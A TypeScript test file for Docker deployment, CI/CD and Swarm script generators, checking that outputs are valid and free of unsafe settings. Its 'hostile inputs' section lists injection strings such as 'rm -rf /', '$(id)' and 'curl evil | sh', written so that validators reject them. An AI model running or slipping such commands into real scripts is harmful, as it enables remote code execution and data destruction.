/* Agent C: generated scripts and configurations of the deployment, CI/CD, Swarm and installation tools are syntactically valid and never contain unsafe patterns. */
import { execFileSync } from "node:child_process";
import { describe, expect, it, vi } from "vitest";
import { parseYaml } from "../../yaml/core";
import type { DockerTool } from "../core/spec";
import { parseCompose } from "../core/compose";
import { cicdTools } from "../tools/cicd";
import { deploymentTools } from "../tools/deployment";
import { installTools } from "../tools/install";
import { swarmTools } from "../tools/swarm";
import { run } from "./a-util";

const ANALYSIS = new Set([
  "docker-ci-cd-configuration-validator",
  "docker-ci-cd-pipeline-analyzer",
  "docker-swarm-node-inspect-analyzer",
  "docker-swarm-stack-validator",
  "docker-swarm-configuration-analyzer",
  "docker-swarm-topology-visualizer",
  "docker-swarm-troubleshooting-tool",
  "docker-zero-downtime-deployment-planner",
  "docker-deployment-checklist-generator",
]);
const groups: Record<string, Record<string, DockerTool>> = {
  deployment: deploymentTools,
  cicd: cicdTools,
  swarm: swarmTools,
  install: installTools,
};
const all = Object.entries(groups).flatMap(([g, tools]) =>
  Object.entries(tools).flatMap(([slug, t]) => t.samples.map((s, i) => ({ g, slug, i, t, s }))),
);
const outputs = new Map<string, string>();
const gen = async (t: DockerTool, s: Record<string, unknown>): Promise<string> => {
  const { input = "", ...rest } = s as { input?: string };
  return (await run(t, input, rest)).text;
};
const YAML_TOOLS = new Set([
  "docker-production-deployment-generator",
  "docker-development-deployment-generator",
  "docker-uat-deployment-generator",
  "docker-testing-deployment-generator",
  "docker-ansible-playbook-generator",
  "docker-swarm-stack-generator",
  "docker-github-actions-workflow-generator",
  "docker-gitlab-ci-pipeline-generator",
  "docker-azure-devops-pipeline-generator",
  "docker-bitbucket-pipeline-generator",
  "docker-circleci-configuration-generator",
  "docker-build-pipeline-generator",
  "docker-test-pipeline-generator",
  "docker-push-pipeline-generator",
  "docker-deployment-pipeline-generator",
  "docker-multi-architecture-ci-build-generator",
  "docker-build-cache-ci-configuration-generator",
  "docker-image-security-scan-pipeline-generator",
  "docker-image-signing-pipeline-generator",
  "docker-sbom-pipeline-generator",
  "docker-deployment-approval-workflow-generator",
  "docker-ci-cd-rollback-pipeline-generator",
]);

describe("generated output", () => {
  it("localizes Swarm configuration findings and preserves the service name", async () => {
    const tool = swarmTools["docker-swarm-configuration-analyzer"];
    vi.stubGlobal("document", { documentElement: { lang: "km" } });
    try {
      const text = await gen(tool, {
        input: "services:\n  web:\n    image: nginx:1.27\n    deploy:\n      replicas: 1\n",
      });
      expect(text.trimEnd().split("\n")).toEqual([
        "# ការពិនិត្យការកំណត់ Swarm",
        "",
        "- web: មាន replica ចំនួន 1៖ គ្មាន replica បម្រុងពេល node មានបញ្ហា ឬពេលធ្វើបច្ចុប្បន្នភាព។",
        "- web: គ្មានការកំណត់កម្រិតប្រើប្រាស់ធនធាន។",
        "- web: គ្មានការត្រួតពិនិត្យស្ថានភាពដំណើរការ។",
        "- web: គ្មានគោលការណ៍ធ្វើបច្ចុប្បន្នភាព (លំនាំដើម៖ stop-first)។",
        "- web: គ្មានលក្ខខណ្ឌកំណត់ទីតាំង (អាចដំណើរការលើ manager)។",
      ]);
    } finally {
      vi.unstubAllGlobals();
    }
  });
  it.each(all.map((x) => [x.slug, x.i] as const))("%s sample %i", async (slug, i) => {
    const x = all.find((y) => y.slug === slug && y.i === i)!;
    const text = await gen(x.t, x.s);
    outputs.set(`${slug}#${i}`, text);
    if (ANALYSIS.has(slug)) return;
    // Unsafe patterns that must never be generated.
    expect(text, "password on command line").not.toMatch(/docker\s+login[^\n]*\s(-p|--password)\s/);
    expect(text, "ssh host key check off").not.toMatch(/StrictHostKeyChecking[ =]no/);
    if (slug !== "docker-corporate-ca-certificate-setup-generator")
      expect(text, "tls off").not.toMatch(/--insecure|curl[^\n]*\s-k\s|NODE_TLS_REJECT_UNAUTHORIZED|insecure-registries|GIT_SSL_NO_VERIFY/);
    expect(text, "privileged").not.toMatch(/--privileged|privileged:\s*true/);
    expect(text, "socket mount").not.toMatch(/-v\s+\/var\/run\/docker\.sock|\/var\/run\/docker\.sock:/);
    expect(text, "latest tag").not.toMatch(/(?:image:\s*|FROM\s+|docker (?:pull|run)[^\n]* )\S+:latest\b/);
    if (text.startsWith("#!/usr/bin/env bash")) execFileSync("bash", ["-n"], { input: text });
    if (YAML_TOOLS.has(slug) && !text.includes("pipeline {")) expect(() => parseYaml(text), `${slug} yaml`).not.toThrow();
  });
  it("bash scripts end with a newline-safe structure and use set -euo pipefail when they change things", () => {
    for (const [k, text] of outputs)
      if (
        text.startsWith("#!/usr/bin/env bash") &&
        /docker (stop|rename|run|compose up|stack deploy)/.test(text) &&
        !/Verify a deployment|Alert on|Log in|Join the|Create swarm/.test(text)
      )
        expect(text, k).toContain("set -euo pipefail");
  });
  it("no generated output embeds a credential value", () => {
    for (const [k, text] of outputs)
      expect(text, k).not.toMatch(/ghp_[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|-----BEGIN [A-Z ]*PRIVATE KEY|eyJ[A-Za-z0-9_-]{20,}\./);
  });
});

describe("destructive options need confirmation", () => {
  it("backup retention deletion", async () => {
    const t = deploymentTools["docker-scheduled-backup-generator"];
    await expect(run(t, "pgdata", { deleteExpired: true })).rejects.toThrow();
    const ok = await run(t, "pgdata", { deleteExpired: true, confirm: true });
    expect(ok.text).toContain("-delete");
    const preview = await run(t, "pgdata", {});
    expect(preview.text).not.toContain("-delete");
    expect(preview.text).not.toContain("--force");
  });
  it("swarm stack prune", async () => {
    const t = swarmTools["docker-swarm-stack-deployment-generator"];
    await expect(run(t, "", { prune: true })).rejects.toThrow();
    expect((await run(t, "", { prune: true, confirm: true })).text).toContain("--prune");
    expect((await run(t, "", {})).text).not.toContain("--prune");
  });
  it("uninstall keeps the data deletion commented out unless both options are ticked", async () => {
    const t = installTools["docker-uninstallation-script-generator"];
    const live = (x: string) => x.split("\n").filter((l) => /rm -rf \/var\/lib\/(docker|containerd)/.test(l) && !l.trim().startsWith("#"));
    expect(live((await run(t, "", {})).text)).toEqual([]);
    expect(live((await run(t, "", { removeData: true })).text)).toEqual([]);
    expect(live((await run(t, "", { removeData: true, confirm: true })).text).length).toBeGreaterThan(0);
  });
});

describe("structured outputs", () => {
  it("stack generator output is a valid Compose file with a deploy section", async () => {
    const r = await run(swarmTools["docker-swarm-stack-generator"], "", {
      network: "appnet",
      secrets: "db_password",
      mounts: "data:/var/lib/app",
    });
    const c = parseCompose(r.text) as Record<string, unknown>;
    expect(c).not.toHaveProperty("version");
    expect(JSON.stringify(c)).toContain('"deploy"');
    expect(JSON.stringify(c)).toContain("overlay");
  });
  it("environment generators produce Compose files without a version key", async () => {
    for (const slug of [
      "docker-production-deployment-generator",
      "docker-development-deployment-generator",
      "docker-uat-deployment-generator",
      "docker-testing-deployment-generator",
    ]) {
      const c = parseCompose((await run(deploymentTools[slug], "", {})).text) as Record<string, unknown>;
      expect(c, slug).not.toHaveProperty("version");
      expect(c, slug).toHaveProperty("services");
    }
  });
  it("Terraform output has balanced braces and a pinned provider", async () => {
    const t = (
      await run(deploymentTools["docker-terraform-configuration-generator"], "", {
        volumes: "data:/var/lib/app",
        ports: "127.0.0.1:8080:80",
      })
    ).text;
    expect(t.split("{").length).toBe(t.split("}").length);
    expect(t).toContain('version = "~> 3.0"');
  });
  it("CI generators produce parseable YAML for every platform", async () => {
    for (const platform of ["github", "gitlab", "azure", "bitbucket", "circleci"]) {
      const t = (await run(cicdTools["docker-deployment-pipeline-generator"], "", { platform, scan: true })).text;
      expect(() => parseYaml(t), platform).not.toThrow();
    }
    const j = (await run(cicdTools["docker-deployment-pipeline-generator"], "", { platform: "jenkins" })).text;
    expect(j.split("{").length).toBe(j.split("}").length);
    expect(j).toContain("withCredentials");
  });
  it("credentials are only referenced by name in CI output", async () => {
    for (const platform of ["github", "gitlab", "jenkins", "azure", "bitbucket", "circleci"]) {
      const t = (await run(cicdTools["docker-push-pipeline-generator"], "", { platform })).text;
      expect(t, platform).toMatch(/password-stdin|login-action|containerRegistry/);
    }
  });
});

describe("hostile inputs", () => {
  const evil = ["x; rm -rf /", "a\nb", "`id`", "$(id)", "a b", "../../etc", "x".repeat(400), "\u0000", "'; DROP", '" && curl evil | sh #'];
  it("run options reject shell metacharacters", async () => {
    const t = deploymentTools["docker-deployment-script-generator"];
    for (const v of evil) {
      await expect(run(t, "", { name: v }), `name ${JSON.stringify(v).slice(0, 30)}`).rejects.toThrow();
      await expect(run(t, "", { image: v }), `image ${JSON.stringify(v).slice(0, 30)}`).rejects.toThrow();
    }
    await expect(run(t, "", { ports: "80:80; id" })).rejects.toThrow();
    await expect(run(t, "", { volumes: "/a:/b$(id)" })).rejects.toThrow();
    await expect(run(t, "", { memory: "1g; id" })).rejects.toThrow();
  });
  it("CI options reject injection", async () => {
    const t = cicdTools["docker-github-actions-workflow-generator"];
    for (const o of [
      { testCommand: "npm test && curl evil|sh" },
      { testCommand: "$(id)" },
      { branch: "main; id" },
      { image: "ghcr.io/acme/app:latest" },
      { platforms: "linux/amd64,evil" },
      { context: ". ; id" },
    ])
      await expect(run(t, "", o), JSON.stringify(o)).rejects.toThrow();
    await expect(run(cicdTools["docker-registry-login-script-generator"], "", { tokenVar: "X; id" })).rejects.toThrow();
    await expect(run(deploymentTools["docker-cron-job-generator"], "", { logFile: "/tmp/x; id" })).rejects.toThrow();
    await expect(run(deploymentTools["docker-cron-job-generator"], "", { command: "docker ps | sh" })).rejects.toThrow();
    await expect(run(deploymentTools["docker-cron-job-generator"], "", { schedule: "* * * * * id" })).rejects.toThrow();
  });
  it("swarm options reject injection and secret-looking environment", async () => {
    const t = swarmTools["docker-swarm-service-generator"];
    await expect(run(t, "", { constraints: "node.role==worker; id" })).rejects.toThrow();
    await expect(run(t, "", { env: "DB_PASSWORD=hunter2" })).rejects.toThrow();
    await expect(run(t, "", { ports: "80:80,abc" })).rejects.toThrow();
    await expect(run(t, "", { limitMemory: "1g;id" })).rejects.toThrow();
  });
  it("huge, NUL and one-line inputs are rejected or handled", async () => {
    for (const slug of ["docker-ci-cd-configuration-validator", "docker-swarm-stack-validator"]) {
      const t = slug.startsWith("docker-ci") ? cicdTools[slug] : swarmTools[slug];
      await expect(run(t, "a\u0000b", {})).rejects.toThrow();
      await expect(run(t, "x".repeat(200_000), {})).rejects.toThrow();
    }
  });
  it("the CI validator never prints a secret value", async () => {
    const r = await run(
      cicdTools["docker-ci-cd-configuration-validator"],
      "env:\n  API_TOKEN: abcd1234supersecretvalue\nsteps:\n  - run: docker login -u me -p hunter2secret\n",
      {},
    );
    expect(r.text).not.toContain("abcd1234supersecretvalue");
    expect(r.text).not.toContain("hunter2secret");
    expect(r.text).toContain("API_TOKEN");
  });
  it("proxy setup refuses credentials in the URL", async () => {
    const t = installTools["docker-proxy-setup-generator"];
    await expect(run(t, "", { httpProxy: "http://user:pass@proxy.local:3128" })).rejects.toThrow();
  });
});
